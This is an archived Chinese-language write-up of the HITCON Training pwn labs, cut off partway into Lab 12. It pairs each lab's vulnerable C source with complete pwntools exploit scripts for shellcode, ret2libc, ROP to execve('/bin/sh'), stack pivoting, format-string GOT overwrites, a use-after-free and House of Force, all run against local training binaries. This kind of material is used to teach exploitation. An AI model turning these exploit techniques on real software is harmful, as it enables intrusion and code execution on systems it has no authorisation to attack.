---
title: HITCON Training Pwn Writeup
author: X1r0z
blog_name: X1r0z Blog
blog_url: https://exp10it.io/
source_url: https://exp10it.io/posts/hitcon-training-pwn-writeup
published_at: '2024-11-12'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- Pwn
- ROP
- Heap
summary: HITCON Training Pwn Writeup
license: 版权归原作者所有
content_hash: sha256:c2434f7a5821c69c9c71f060001e1094b7c792eb4005932796070b8d0427f14e
---

> **原文标题**：HITCON Training Pwn Writeup
> **作者 / 博客**：X1r0z（[X1r0z Blog](https://exp10it.io/)）
> **原文链接**：<https://exp10it.io/posts/hitcon-training-pwn-writeup>
> **发布日期**：2024-11-12 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## Table of contents

Open Table of contents

- [前言](#%E5%89%8D%E8%A8%80)
- [Lab 1 - sysmagic](#lab-1---sysmagic)
- [Lab 2 - orw](#lab-2---orw)
- [Lab 3 - ret2sc](#lab-3---ret2sc)
- [Lab 4 - ret2lib](#lab-4---ret2lib)
- [Lab 5 - simplerop](#lab-5---simplerop)
- [Lab 6 - migration](#lab-6---migration)
- [Lab 7 - crack](#lab-7---crack)
- [Lab 8 - craxme](#lab-8---craxme)
- [Lab 9 - playfmt](#lab-9---playfmt)
- [Lab 10 - hacknote](#lab-10---hacknote)
- [Lab 11 - bamboobox](#lab-11---bamboobox)
- [Lab 12 - secretgarden](#lab-12---secretgarden)
- [Lab 13 - heapcreator](#lab-13---heapcreator)
- [Lab 14 - magicheap](#lab-14---magicheap)
- [Lab 15 - zoo](#lab-15---zoo)

## 前言

GitHub: <https://github.com/scwuaptx/HITCON-Training>

## Lab 1 - sysmagic

熟悉下 gdb 的用法, 在调试时使用 `set $eip=0xabcd` 控制程序流程

![image-20241029203745455](./images/01.webp)

## Lab 2 - orw

```bash
[*] '/home/ubuntu/Pwn/HITCON-Training/LAB/lab2/orw.bin'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        No PIE (0x8048000)
    Stack:      Executable
    RWX:        Has RWX segments
    Stripped:   No
```

传入 shellcode 就会执行, 读 flag 即可

```python
from pwn import *

context.arch = 'i386'
context.terminal = ['tmux', 'splitw', '-h']

p = process('./orw.bin')

sc = asm('''
    jmp hello

write :
    pop ebx
    mov eax, 5
    mov ecx, 0
    int 0x80

    mov ebx, eax
    mov ecx, esp
    mov edx, 0x80
    mov eax, 3
    int 0x80

    mov edx, eax
    mov ebx, 1
    mov eax, 4
    int 0x80

hello :
    call write
    .ascii "/flag"
    .byte 0
''')

gdb.attach(p)
p.sendlineafter(b':', sc)
p.interactive()
```

## Lab 3 - ret2sc

```c
#include <stdio.h>

char name[50];

int main(){
	setvbuf(stdout,0,2,0);
	printf("Name:");
	read(0,name,50);
	char buf[20];
	printf("Try your best:");
	gets(buf);
	return ;
}
```

```bash
[*] '/home/ubuntu/Pwn/HITCON-Training/LAB/lab3/ret2sc'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX unknown - GNU_STACK missing
    PIE:        No PIE (0x8048000)
    Stack:      Executable
    RWX:        Has RWX segments
    Stripped:   No
```

ret2shellcode, 需要将 shellcode 放入 bss 段段 name 数组内

不过高版本内核好像无法执行, 跟之前 NTUSTISC 的一道题目类似, 就不写 exp 了

## Lab 4 - ret2lib

```c
#include <stdio.h>

void See_something(unsigned int addr){
	int *address ;
	address = (int *)addr ;
	printf("The content of the address : %p\n",*address);
};

void Print_message(char *mesg){
	char buf[48];
	strcpy(buf,mesg);
	printf("Your message is : %s",buf);
}

int main(){
	char address[10] ;
	char message[256];
	unsigned int addr ;
	puts("###############################");
	puts("Do you know return to library ?");
	puts("###############################");
	puts("What do you want to see in memory?");
	printf("Give me an address (in dec) :");
	fflush(stdout);
	read(0,address,10);
	addr = strtol(address);
	See_something(addr) ;
	printf("Leave some message for me :");
	fflush(stdout);
	read(0,message,256);
	Print_message(message);
	puts("Thanks you ~");
	return 0 ;
}
```

```bash
[*] '/home/ubuntu/Pwn/HITCON-Training/LAB/lab4/ret2lib'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
```

ret2libc

先通过任意地址读取拿到 GOT 表内 puts 的物理地址, 然后计算 libc 基址, 最后 ret 到 system 地址

```python
from pwn import *

context.arch = 'i386'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

p = process('./ret2lib')
e = ELF('./ret2lib')
libc = e.libc

puts_got = 0x804a01c

p.recvuntil(b':')
p.sendline(str(puts_got).encode())
p.recvuntil(b': ')

puts_addr = int(p.recvuntil(b'\n').strip().decode(), 16)
print('leak puts addr', hex(puts_addr))

libc_base_addr = puts_addr - libc.symbols['puts']
print('libc base addr:', hex(libc_base_addr))

system_addr = libc_base_addr + libc.symbols['system']
bin_sh_addr = 0x804829e # ROPgadget --binary ret2lib --string 'sh'

payload = flat([
    b'a' * 60,
    system_addr,
    0xdeadbeef,
    bin_sh_addr
])

p.sendlineafter(b':', payload)
p.interactive()
```

## Lab 5 - simplerop

```c
#include <stdio.h>

int main(){
	char buf[20];
	puts("ROP is easy is'nt it ?");
	printf("Your input :");
	fflush(stdout);
	read(0,buf,100);

}
```

```bash
[*] '/home/ubuntu/Pwn/HITCON-Training/LAB/lab5/simplerop'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
```

ret2syscall

因为传入 execve 的第一个参数 (filename) 得是指向字符串类型的**指针**, 所以需要先用几个 gadget 将 `/bin/sh` 写入 data/bss 段上

写 `/bin/sh` 的汇编大致如下, 其中 buf addr 为 data/bss 段上的地址

```asm
mov eax, "/bin"
mov edx, <buf addr>
mov dword ptr edx, eax
mov eax, "/sh\0"
mov edx, <buf addr + 4>
mov dword ptr edx, eax
```

后续就是 syscall 调用 execve 了

```python
from pwn import *

context.arch = 'i386'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

p = process('./simplerop')

pop_eax_ret = 0x080bae06
pop_edx_ecx_ebx_ret = 0x0806e850
pop_edx_ret = 0x0806e82a
int_0x80 = 0x080493e1
mov_dword_ptr_edx_eax_ret = 0x0809a15d

buf_addr = 0x080ea060

payload = flat([
    b'a' * 32,
    pop_eax_ret,
    b'/bin',
    pop_edx_ret,
    buf_addr,
    mov_dword_ptr_edx_eax_ret,
    pop_eax_ret,
    b'/sh\0',
    pop_edx_ret,
    buf_addr + 4,
    mov_dword_ptr_edx_eax_ret,
    pop_eax_ret,
    0xb,
    pop_edx_ecx_ebx_ret,
    0,
    0,
    buf_addr,
    int_0x80
])

print('length:', len(payload))

# gdb.attach(p)
p.sendlineafter(b':', payload)
p.interactive()
```

## Lab 6 - migration

```c
#include <stdio.h>

int count = 1337 ;

int main(){
	if(count != 1337)
		_exit(1);
	count++;
	char buf[40];
	setvbuf(stdout,0,2,0);
	puts("Try your best :");
	read(0,buf,64);
	return ;
}
```

```bash
[*] '/home/ubuntu/Pwn/HITCON-Training/LAB/lab6/migration'
    Arch:       i386-32-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
```

栈迁移 (Stack Pivoting)

原理是利用 leave 指令 (`mov esp, ebp`) 控制 esp 寄存器, 以此来转移栈的位置, 适用于可以栈溢出但是 payload 长度有限的情况

对于本题来说, 需要打三段 payload

第一段 payload: 在栈溢出后先 ret 到 read 函数读入 buf_1, 然后通过 leave ret 指令将栈迁移到 buf_1, 并在上面继续 ROP

第二段 payload (buf_1): 调用 puts 函数泄露 puts GOT 地址, 计算 libc 基址, 然后调用 read 函数读入 buf_2, 最后将栈迁移到 buf_2

第三段 payload (buf_2): 调用 system 函数执行 `/bin/sh`

```python
from pwn import *
import time

context.arch = 'i386'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

p = process('./migration')
libc = ELF('./migration').libc

leave_ret = 0x08048504
pop_ebx_ret = 0x0804836d

read_plt = 0x8048380
puts_plt = 0x08048390

puts_got = 0x08049ff0

buf_1 = 0x804b000 - 0x200
buf_2 = buf_1 + 0x100

payload = flat([
    b'a' * 40,
    buf_1, # ebp
    read_plt,
    leave_ret, # migration stack to buf_1
    0, # fd
    buf_1, # buffer
    100, # size
])

print('payload len:', len(payload))

p.sendafter(b':\n', payload) # do not use sendline because the length is enough
time.sleep(1)

buf_1_payload = flat([
    buf_2, # ebp
    puts_plt,
    pop_ebx_ret,
    puts_got,
    read_plt,
    leave_ret, # migration stack to buf_2
    0,
    buf_2,
    100
])

p.sendline(buf_1_payload)
time.sleep(1)

puts_addr = u32(p.recv(4))
libc_addr = puts_addr - libc.symbols['puts']
system_addr = libc_addr + libc.symbols['system']
bin_sh_addr = libc_addr + next(libc.search(b'/bin/sh'))

# buf_2_payload = flat([
#     0xdeadbeef,
#     system_addr,
#     0xdeadbeef,
#     bin_sh_addr
# ])

buf_2_payload = flat([
    0xdeadbeef,
    system_addr,
    0xdeadbeef,
    buf_2 + 16,
    b'/bin/sh\0'
])

p.sendline(buf_2_payload)
p.interactive()
```

注意 buf_2_payload 有两种写法, 一种是直接利用 libc 内的 `/bin/sh` 字符串, 另一种是将 `/bin/sh` 放在栈上, 再传入对应的栈地址

## Lab 7 - crack

```c
#include <stdio.h>
#include <unistd.h>
#include <time.h>
#include <stdlib.h>

unsigned int password ;

int main(){

	setvbuf(stdout,0,2,0);
	char buf[100];
	char input[16];
	int fd ;
	srand(time(NULL));
	fd = open("/dev/urandom",0);
	read(fd,&password,4);
	printf("What your name ? ");
	read(0,buf,99);
	printf("Hello ,");
	printf(buf);
	printf("Your password :");
	read(0,input,15);
	if(atoi(input) != password){
		puts("Goodbyte");
	}else{
		puts("Congrt!!");
		system("cat /home/crack/flag");
	}
}
```

```bash
[*] '/home/ubuntu/Pwn/HITCON-Training/LAB/lab7/crack'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
```

格式化字符串漏洞, 任意地址读取

注意要计算好字符串的位置, 这个 gdb 调试一下就行

```python
from pwn import *

context.arch = 'i386'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

p = process('./crack')

password_addr = 0x804a048
payload = p32(password_addr) + b'#%10$s#'

print('payload:', payload)
p.sendlineafter(b'? ', payload)

p.recvuntil('#')
password = str(u32(p.recvuntil('#', drop=True)))
print('password:', password)

p.sendafter(b':', password.encode())
p.interactive()
```

## Lab 8 - craxme

```c
#include <stdio.h>

int magic = 0 ;

int main(){
	char buf[0x100];
	setvbuf(stdout,0,2,0);
	puts("Please crax me !");
	printf("Give me magic :");
	read(0,buf,0x100);
	printf(buf);
	if(magic == 0xda){
		system("cat /home/craxme/flag");
	}else if(magic == 0xfaceb00c){
		system("cat /home/craxme/craxflag");
	}else{
		puts("You need be a phd");
	}

}
```

```bash
[*] '/home/ubuntu/Pwn/HITCON-Training/LAB/lab8/craxme'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
```

格式化字符串, 分别要将 bss 段上的 magic 修改为小数字 0xda 和大数字 0xfaceb00c

小数字, 没啥好说的

```python
from pwn import *

context.arch = 'i386'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

p = process('./craxme')

payload = p32(0x804a038) + b'%214c%7$n'

p.recvuntil(b':')
p.sendline(payload)

p.interactive()
```

大数字

```python
from pwn import *

context.arch = 'i386'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

p = process('./craxme')

def fmt(prev, word, index):
    fmtstr = b''
    if prev < word:
        result = word - prev
        fmtstr = b'%' + str(result).encode() + b'c'
    elif prev == word:
        pass
    else:
        result = 256 - prev + word
        fmtstr = b'%' + str(result).encode() + b'c'

    fmtstr += b'%' + str(index).encode() + b'$hhn'
    return fmtstr

magic_addr = 0x804a038
payload = flat([
    magic_addr,
    magic_addr + 1,
    magic_addr + 2,
    magic_addr + 3
])

target = 0xfaceb00c
prev = 4 * 4

for i in range(4):
    payload += fmt(prev, (target >> 8 * i) & 0xff, 7 + i)
    prev = (target >> 8 * i) & 0xff

print('payload:', payload)

p.recvuntil(b':')
p.sendline(payload)
p.interactive()
```

思路就是先往栈上布置 magic 地址本身以及 1-3 位的偏移, 然后分别往这几个地址的末尾写入一个字节 (`%hhn`), 因为地址偏移的效果, 实际上就是按字节修改 magic 的值

当然还有一种 RCE 的方法

```python
from pwn import *

context.arch = 'i386'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

p = process('./craxme')

def fmt(prev, word, index):
    if prev < word:
        result = word - prev
        fmtstr = b'%' + str(result).encode() + b'c'
    elif prev == word:
        pass
    else:
        result = 256 - prev + word
        fmtstr = b'%' + str(result).encode() + b'c'

    fmtstr += b'%' + str(index).encode() + b'$hhn'
    return fmtstr

puts_got = 0x804a018
printf_got = 0x804a010
jmp_to_read_in_main = 0x0804859b
system_plt = 0x08048410

payload = flat([
    puts_got,
    puts_got + 1,
    puts_got + 2,
    puts_got + 3,
    printf_got,
    printf_got + 1,
    printf_got + 2,
    printf_got + 3
])

prev = 4 * 8

for i in range(4):
    payload += fmt(prev, (jmp_to_read_in_main >> 8 * i) & 0xff, 7 + i)
    prev = (jmp_to_read_in_main >> 8 * i) & 0xff

for i in range(4):
    payload += fmt(prev, (system_plt >> 8 * i) & 0xff, 11 + i)
    prev = (system_plt >> 8 * i) & 0xff

print('payload:', payload)

p.recvuntil(b':')
p.sendline(payload)
p.interactive()
```

先把 puts GOT 地址修改为 main 内部的某个地址 (read 之前), 然后修改 printf GOT 地址为 system

这样条件判断的时候就会进入 else, 进而重新执行一遍 main, read 读入 buf 之后传入 printf (system) 函数, 实现 RCE

## Lab 9 - playfmt

```c
#include <stdio.h>
#include <unistd.h>
#include <string.h>

char buf[200] ;

void do_fmt(){
	while(1){
		read(0,buf,200);
		if(!strncmp(buf,"quit",4))
			break;
		printf(buf);
	}
	return ;
}

void play(){
	puts("=====================");
	puts("  Magic echo Server");
	puts("=====================");
	do_fmt();
	return;
}

int main(){
	setvbuf(stdout,0,2,0);
	play();
	return;
}
```

```bash
[*] '/home/ubuntu/Pwn/HITCON-Training/LAB/lab9/playfmt'
    Arch:       i386-32-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)
    Stripped:   No
```

buf 位于 bss 段, 无法直接在 buf 里面构造地址进行任意地址写入

这道题感觉做起来稍微有点复杂 (我太菜了), 需要利用栈上的指向栈上元素的指针 (指针链) (参考 0xGame 2024 Week 3 fmt2orw)

![image-20241108170551587](./images/02.webp)

如上图 a b c d 四个栈上元素, a 指针指向 b, b 指针指向 c, c 上存放某个地址, d 暂时先不考虑

```bash
a -> b -> c
```

因为 `%n` 是对地址解引用然后再写入, 所以如果想修改栈上元素的话, 必须得找到一个指向栈上元素的指针, 例如我们可以通过 b 来修改 c

但是这样的话我们只能修改 c 的最后一个 byte, 因此需要再借助一个指针 a, 先通过指针 a 不断改变 b 的指向, 使其指向 c 的每一个 byte (c + offset), 这样就可以按 byte 修改栈上元素 c

这道题的一种思路是泄露 libc 基址, 然后修改 printf GOT 为 system (应该也有其它解法)

不过这里我们需要通过通过 a 指针和 b 指针修改两个栈上的元素 c 和 d, 这是因为写入 printf GOT 的时候必须要一次性完成, 如果 system 地址只写了一半, 那么下一次循环调用 printf 的时候就会报错

```python
from pwn import *
from time import sleep

context.arch = 'i386'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

p = process('./playfmt')
e = ELF('./playfmt')
libc = e.libc

def fmt_byte(num, index):
    if num == 0:
        return b'%' + str(index).encode() + b'$hhn\x00'
    else:
        return b'%' + str(num).encode() + b'c%' + str(index).encode() + b'$hhn\x00'

def fmt_word(num, index):
    if num == 0:
        return b'%' + str(index).encode() + b'$hhn\x00'
    else:
        return b'%' + str(num).encode() + b'c%' + str(index).encode() + b'$hn\x00'

printf_got = 0x0804a010

p.recvuntil(b'=\n')
p.recvuntil(b'=\n')

p.sendline(b'%15$p')
libc_start_call_main_121_addr = int(p.recvuntil(b'\n', drop=True), 16)

offset = 0xf7d90560 - 0xf7d904a0
libc_start_main_addr = libc_start_call_main_121_addr - 121 + offset
libc_base_addr = libc_start_main_addr - libc.symbols['__libc_start_main']
system_addr = libc_base_addr + libc.symbols['system']

print('printf got', hex(printf_got))
print('system addr', hex(system_addr))

# ebp 指针链
p.sendline(b'%6$s\x00')
ptr_addr_1 = u32(p.recv(4))
print('ptr addr 1', hex(ptr_addr_1))

for i in range(4):
    p.sendline(fmt_byte((ptr_addr_1 + i) & 0xff, 6))
    sleep(0.1)

    p.sendline(fmt_byte((printf_got >> i * 8) & 0xff, 10))
    sleep(0.1)

# reset ptr
p.sendline(fmt_byte(ptr_addr_1 & 0xff, 6))
sleep(0.1)

ptr_addr_2 = ptr_addr_1 - 4
print('ptr addr 2', hex(ptr_addr_2))

for i in range(4):
    p.sendline(fmt_byte((ptr_addr_2 + i) & 0xff, 6))
    sleep(0.1)

    p.sendline(fmt_byte(((printf_got + 2) >> i * 8) & 0xff, 10))
    sleep(0.1)

# reset ptr
p.sendline(fmt_byte(ptr_addr_2 & 0xff, 6))
sleep(0.1)

high_bytes = (system_addr >> 16) & 0xffff
low_bytes = system_addr & 0xffff
print(high_bytes > low_bytes)

payload = f'%{low_bytes}c%14$hn%{high_bytes - low_bytes}c%13$hn\x00'
p.sendline(payload)
p.sendline(b'/bin/sh')

p.interactive()
```

![image-20241108171927473](./images/03.webp)

## Lab 10 - hacknote

```c
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>

struct note {
	void (*printnote)();
	char *content ;
};

struct note *notelist[5];
int count = 0;

void print_note_content(struct note *this){
	puts(this->content);
}
void add_note(){
	int i ;
	char buf[8];
	int size ;
	if(count > 5){
		puts("Full");
		return ;
	}
	for(i = 0 ; i < 5 ; i ++){
		if(!notelist[i]){
			notelist[i] = (struct note*)malloc(sizeof(struct note));
			if(!notelist[i]){
				puts("Alloca Error");
				exit(-1);
			}
			notelist[i]->printnote = print_note_content;
			printf("Note size :");
			read(0,buf,8);
			size = atoi(buf);
			notelist[i]->content = (char *)malloc(size);
			if(!notelist[i]->content){
				puts("Alloca Error");
				exit(-1);
			}
			printf("Content :");
			read(0,notelist[i]->content,size);
			puts("Success !");
			count++;
			break;
		}
	}
}

void del_note(){
	char buf[4];
	int idx ;
	printf("Index :");
	read(0,buf,4);
	idx = atoi(buf);
	if(idx < 0 || idx >= count){
		puts("Out of bound!");
		_exit(0);
	}
	if(notelist[idx]){
		free(notelist[idx]->content);
		free(notelist[idx]);
		puts("Success");
	}
}

void print_note(){
	char buf[4];
	int idx ;
	printf("Index :");
	read(0,buf,4);
	idx = atoi(buf);
	if(idx < 0 || idx >= count){
		puts("Out of bound!");
		_exit(0);
	}
	if(notelist[idx]){
		notelist[idx]->printnote(notelist[idx]);
	}
}

void magic(){
	system("cat /home/hacknote/flag");
}

void menu(){
	puts("----------------------");
	puts("       HackNote       ");
	puts("----------------------");
	puts(" 1. Add note          ");
	puts(" 2. Delete note       ");
	puts(" 3. Print note        ");
	puts(" 4. Exit              ");
	puts("----------------------");
	printf("Your choice :");
};

int main(){
	setvbuf(stdout,0,2,0);
	setvbuf(stdin,0,2,0);
	char buf[4];
	while(1){
		menu();
		read(0,buf,4);
		switch(atoi(buf)){
			case 1 :
				add_note();
				break ;
			case 2 :
				del_note();
				break ;
			case 3 :
				print_note();
				break ;
			case 4 :
				exit(0);
				break ;
			default :
				puts("Invalid choice");
				break ;

		}
	}
	return 0;
}
```

在 del_note 的时候虽然 free 了 note->content 和 note 指针指向的 chunk, 但是指针本身并没有被清空, 因此存在 UAF

较小的 chunk 被回收时会放入 fastbin, 这是一个后进先出 (LIFO) 的结构

将 note 和 content 构造成两个不同的长度的 chunk (例如 0x8 和 0x40), 这样在 free 时两个 chunk 就会被放入不同大小的 fastbin

```bash
0x10: note chunk 1 -> note chunk 0

0x50: content chunk 1 -> content chunk 0
```

后续再申请两个 0x8 的 chunk, 这样通过 content 就能够控制 note 1 的内容, 将 printnote 指针修改为 system 地址, 就可以实现 RCE

```python
from pwn import *

context.arch = 'i386'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

p = process('./hacknote')

def add_note(size, content):
    p.recvuntil(b'choice :')
    p.sendline(b'1')

    p.recvuntil(b'size :')
    p.sendline(str(size).encode())
    p.recvuntil(b'Content :')
    p.sendline(content)

def del_note(index):
    p.recvuntil(b'choice :')
    p.sendline(b'2')

    p.recvuntil(b'Index :')
    p.sendline(str(index).encode())

def print_note(index):
    p.recvuntil(b'choice :')
    p.sendline(b'3')

    p.recvuntil(b'Index :')
    p.sendline(str(index).encode())

system_plt = 0x8048500 + 6 # avoid \x00

add_note(0x40, b'aaaa')
add_note(0x40, b'bbbb')

del_note(1)
del_note(0)

add_note(0x8, p32(system_plt) + b';sh;')
print_note(1)

p.interactive()
```

## Lab 11 - bamboobox

```c
#include <stdio.h>
#include <unistd.h>
#include <stdlib.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
struct item{
	int size ;
	char *name ;
};

struct item itemlist[100] = {0};

int num ;

void hello_message(){
	puts("There is a box with magic");
	puts("what do you want to do in the box");
}

void goodbye_message(){
	puts("See you next time");
	puts("Thanks you");
}

struct box{
	void (*hello_message)();
	void (*goodbye_message)();
};

void menu(){
	puts("----------------------------");
	puts("Bamboobox Menu");
	puts("----------------------------");
	puts("1.show the items in the box");
	puts("2.add a new item");
	puts("3.change the item in the box");
	puts("4.remove the item in the box");
	puts("5.exit");
	puts("----------------------------");
	printf("Your choice:");
}

void show_item(){
	int i ;
	if(!num){
		puts("No item in the box");
	}else{
		for(i = 0 ; i < 100; i++){
			if(itemlist[i].name){
				printf("%d : %s",i,itemlist[i].name);
			}
		}
		puts("");
	}
}

int add_item(){

	char sizebuf[8] ;
	int length ;
	int i ;
	int size ;
	if(num < 100){
		printf("Please enter the length of item name:");
		read(0,sizebuf,8);
		length = atoi(sizebuf);
		if(length == 0){
			puts("invaild length");
			return 0;
		}
		for(i = 0 ; i < 100 ; i++){
			if(!itemlist[i].name){
				itemlist[i].size = length ;
				itemlist[i].name = (char*)malloc(length);
				printf("Please enter the name of item:");
				size = read(0,itemlist[i].name,length);
				itemlist[i].name[size] = '\x00';
				num++;
				break;
			}
		}

	}else{
		puts("the box is full");
	}
	return 0;
}

void change_item(){

	char indexbuf[8] ;
	char lengthbuf[8];
	int length ;
	int index ;
	int readsize ;

	if(!num){
		puts("No item in the box");
	}else{
		printf("Please enter the index of item:");
		read(0,indexbuf,8);
		index = atoi(indexbuf);
		if(itemlist[index].name){
			printf("Please enter the length of item name:");
			read(0,lengthbuf,8);
			length = atoi(lengthbuf);
			printf("Please enter the new name of the item:");
			readsize = read(0,itemlist[index].name,length);
			*(itemlist[index].name + readsize) = '\x00';
		}else{
			puts("invaild index");
		}

	}

}

void remove_item(){
	char indexbuf[8] ;
	int index ;

	if(!num){
		puts("No item in the box");
	}else{
		printf("Please enter the index of item:");
		read(0,indexbuf,8);
		index = atoi(indexbuf);
		if(itemlist[index].name){
			free(itemlist[index].name);
			itemlist[index].name = 0 ;
			itemlist[index].size = 0 ;
			puts("remove successful!!");
			num-- ;
		}else{
			puts("invaild index");
		}
	}
}

void magic(){
	int fd ;
	char buffer[100];
	fd = open("/home/bamboobox/flag",O_RDONLY);
	read(fd,buffer,sizeof(buffer));
	close(fd);
	printf("%s",buffer);
	exit(0);
}

int main(){

	char choicebuf[8];
	int choice;
	struct box *bamboo ;
	setvbuf(stdout,0,2,0);
	setvbuf(stdin,0,2,0);
	bamboo = malloc(sizeof(struct box));
	bamboo->hello_message = hello_message;
	bamboo->goodbye_message = goodbye_message ;
	bamboo->hello_message();

	while(1){
		menu();
		read(0,choicebuf,8);
		choice = atoi(choicebuf);
		switch(choice){
			case 1:
				show_item();
				break;
			case 2:
				add_item();
				break;
			case 3:
				change_item();
				break;
			case 4:
				remove_item();
				break;
			case 5:
				bamboo->goodbye_message();
				exit(0);
				break;
			default:
				puts("invaild choice!!!");
				break;

		}
	}

	return 0 ;
}
```

拿了 glibc 2.27 做 patch

change_item 的时候并没有使用先前的 size, 而是选择读取一个 size 然后 read, 存在堆溢出 (Heap Overflow)

这道题的思路是 House of Force, 即通过溢出的手段修改 top chunk 的 size 位, 将其变为一个很大的数 (0xffffffff)

后续再用 malloc 申请一个负数大小的 chunk , 这样就会拿到前面的 chunk, 实现了任意地址写入

```python
from pwn import *

context.arch = 'amd64'
context.terminal = ['tmux', 'splitw', '-h']
context.log_level = 'debug'

p = process('./bamboobox_patch')

def show_item():
    p.recvuntil(b':')
    p.sendline(b'1')

def add_item(length, name):
    p.recvuntil(b':')
    p.sendline(b'2')
    p.recvuntil(b':')
    p.sendline(str(length).encode())
    p.recvuntil(b':')
    p.sendline(name)

def change_item(idx, length, name):
    p.recvuntil(b':')
    p.sendline(b'3')
    p.recvuntil(b':')
    p.sendline(str(idx).encode())
    p.recvuntil(b':')
    p.sendline(str(length).encode())
    p.recvuntil(b':')
    p.sendline(name)

def remove_item(idx):
    p.recvuntil(b':')
    p.sendline(b'4')
    p.recvuntil(b':')
    p.sendline(str(idx).encode())

magic = 0x0000000000400d49

# House of Force
# 先将 top chunk 的 size 改成一个非常大的数
# 然后通过计算 new chunk 和 old chunk 的位置关系, 计算下一次 malloc 需要分配的大小
# 最终调节 top chunk 的位置, 实现任意地址写

# new top chunk = old top + nb + 16
# nb = new top - old top - 16

add_item(0x60, b'dada')
change_item(0, 0x70, b'a' * 0x60 + p64(0) + p64(0xffffffffffffffff))

nb = 0x603250 - 0x6032e0 - 0x10 # - 0xa0

add_item(nb, b'dada')
add_item(0x20, p64(magic) + p64(magic))

p.interactive()
```

注意需要计算 nb (malloc 的大小), 规则是 (new top - old top - 16), new top 是你想任意写入的地址, old top 是修改 size 之前的地址, 0x10 是 chunk header 的大小

当然也可以不用这么麻烦, 其实就是 top chunk 指针需要往前移动几个字节

box chunk 的大小是 0x20, 后续申请的 chunk 大小是 0x70, 然后再加上一个 chunk header, 0x20 + 0x70 + 0x10 = 0xa0

heap 结构

![image-20241111133538980](./images/04.webp)

修改 top chunk size 后的 heap

![image-20241111133604039](./images/05.webp)

## Lab 12 - secretgarden

```c
#include <stdio.h>
#include <signal.h>
#include <string.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#define TIMEOUT 60

struct flower{
	int vaild ;
	char *name ;
	char color[24] ;
};

struct flower* flowerlist[100] ;
unsigned int flowercount = 0 ;

void menu(){
	puts("");
	puts("☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ");
	puts("☆         Baby Secret Garden      ☆ ");
	puts("☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ☆ ");
	puts("");
	puts("  1 . Raise a flower " );
	puts("  2 . Visit the garden ");
	puts("  3 . Remove a flower from the garden");
	puts("  4 . Clean the garden");
	puts("  5 . Leave the garden");
	puts("");
	printf("Your choice : ");
}

int add(){
	struct flower *newflower = NULL ;
	char *buf = NULL ;
	unsigned size =0;
	unsigned index ;
	if(flowercount < 100){
		newflower = malloc(sizeof(struct flower));
		memset(newflower,0,sizeof(struct flower));
		printf("Length of the name :");
		if(scanf("%u",&size)== EOF) exit(-1);
		buf = (char*)malloc(size);
		if(!buf){
			puts("Alloca error !!");
			exit(-1);
		}
		printf("The name of flower :");
		read(0,buf,size);
		newflower->name = buf ;
		printf("The color of the flower :");
		scanf("%23s",newflower->color);
		newflower->vaild = 1 ;
		for(index = 0 ; index < 100 ; index++ ){
			if(!flowerlist[index]){
				flowerlist[index] = newflower ;
				break ;
			}
		}
		flowercount++ ;
		puts("Successful !");
	}else{
		puts("The garden is overflow");
	}
}

int del(){
	unsigned int index ;
	if(!flowercount){
		puts("No flower in the garden");
	}else{
		printf("Which flower do you want to remove from the garden:");
		scanf("%d",&index);
		if(index < 0 ||index >= 100 || !flowerlist[index]){
			puts("Invalid choice");
			return 0 ;
		}
		(flowerlist[index])->vaild = 0 ;
		free((flowerlist[index])->name);
		puts("Successful");
	}
}

void magic(){
    int fd ;
    char buffer[100];
    fd = open("/home/babysecretgarden/flag",O_RDONLY);
    read(fd,buffer,sizeof(buffer));
    close(fd);
    printf("%s",buffer);
    exit(0);
}

void clean(){
	unsigned index ;
	for(index = 0 ; index < 100 ; index++){
		if(flowerlist[index] && (flowerlist[index])->vaild == 0){
			free(flowerlist[index]);
			flowerlist[index] = NULL;
			flowercount--;
		}
	}
	puts("Done!");
}

int visit(){
	unsigned index ;
	if(!flowercount){
		puts("No flower in the garden !");
	}else{
		for(index = 0 ; index < 100 ; index++){
			if(flowerlist[index] && (flowerlist[index])->vaild){
				printf("Name of the flower[%u] :%s\n",index,(flowerlist[index])->name);
				printf("Color of the flower[%u] :%s\n",index,(flowerlist[index])->color);
			}
		}
	}
}

void handler(int signum){
	puts("timeout");
	exit(1);
}
void init(){
	int fd;
	fd = open("/dev/urandom",0);
	close(fd);
	setvbuf(stdout,0,2,0);
